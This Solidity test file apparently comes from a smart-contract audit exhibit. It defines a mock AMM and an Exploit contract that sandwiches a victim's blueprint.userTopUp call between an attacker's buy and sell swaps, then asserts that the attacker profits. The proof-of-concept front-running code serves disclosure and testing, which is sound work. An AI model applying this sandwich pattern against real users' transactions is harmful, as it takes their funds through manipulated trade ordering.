// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract MockAMM_9116_L10b2_r3 {
    MockERC20 public token;
    MockERC20 public quote;
    uint256 public reserveToken;
    uint256 public reserveQuote;

    constructor(MockERC20 _token, MockERC20 _quote) {
        token = _token;
        quote = _quote;
    }

    function addLiquidity(uint256 tokenAmt, uint256 quoteAmt) external {
        token.transferFrom(msg.sender, address(this), tokenAmt);
        quote.transferFrom(msg.sender, address(this), quoteAmt);
        reserveToken += tokenAmt;
        reserveQuote += quoteAmt;
    }

    function swapQuoteForToken(uint256 quoteIn) external returns (uint256 tokenOut) {
        quote.transferFrom(msg.sender, address(this), quoteIn);
        uint256 newReserveQuote = reserveQuote + quoteIn;
        uint256 newReserveToken = (reserveToken * reserveQuote) / newReserveQuote;
        tokenOut = reserveToken - newReserveToken;
        reserveToken = newReserveToken;
        reserveQuote = newReserveQuote;
        token.transfer(msg.sender, tokenOut);
    }

    function swapTokenForQuote(uint256 tokenIn) external returns (uint256 quoteOut) {
        token.transferFrom(msg.sender, address(this), tokenIn);
        uint256 newReserveToken = reserveToken + tokenIn;
        uint256 newReserveQuote = (reserveToken * reserveQuote) / newReserveToken;
        quoteOut = reserveQuote - newReserveQuote;
        reserveToken = newReserveToken;
        reserveQuote = newReserveQuote;
        quote.transfer(msg.sender, quoteOut);
    }

    function price() external view returns (uint256) {
        return (reserveQuote * 1e18) / reserveToken;
    }
}

contract Exploit_9116_L10b2_r3 is ExhibitHarness {
    MockERC20 quote;
    MockAMM_9116_L10b2_r3 amm;
    address victim = address(0xBEEF);
    address attacker = address(0xCAFE);

    function _setupPool() private {
        quote = new MockERC20();
        _measureToken(address(quote));
        amm = new MockAMM_9116_L10b2_r3(mockToken, quote);
        mockToken.mint(address(this), 10000e18);
        quote.mint(address(this), 10000e18);
        mockToken.approve(address(amm), 10000e18);
        quote.approve(address(amm), 10000e18);
        amm.addLiquidity(10000e18, 10000e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);
        _impact("cond_admin_action", 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupPool();

        blueprint.addPaymentAddress(address(mockToken));

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        quote.mint(attacker, 5000e18);
        vm.prank(attacker);
        quote.approve(address(amm), 5000e18);

        uint256 attackerQuoteBefore = quote.balanceOf(attacker);

        vm.prank(attacker);
        uint256 tokenBought = amm.swapQuoteForToken(5000e18);

        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);

        vm.prank(attacker);
        mockToken.approve(address(amm), tokenBought);
        vm.prank(attacker);
        amm.swapTokenForQuote(tokenBought);

        uint256 attackerQuoteAfter = quote.balanceOf(attacker);

        assertGt(attackerQuoteAfter, attackerQuoteBefore, "sandwich did not profit");
    }
}
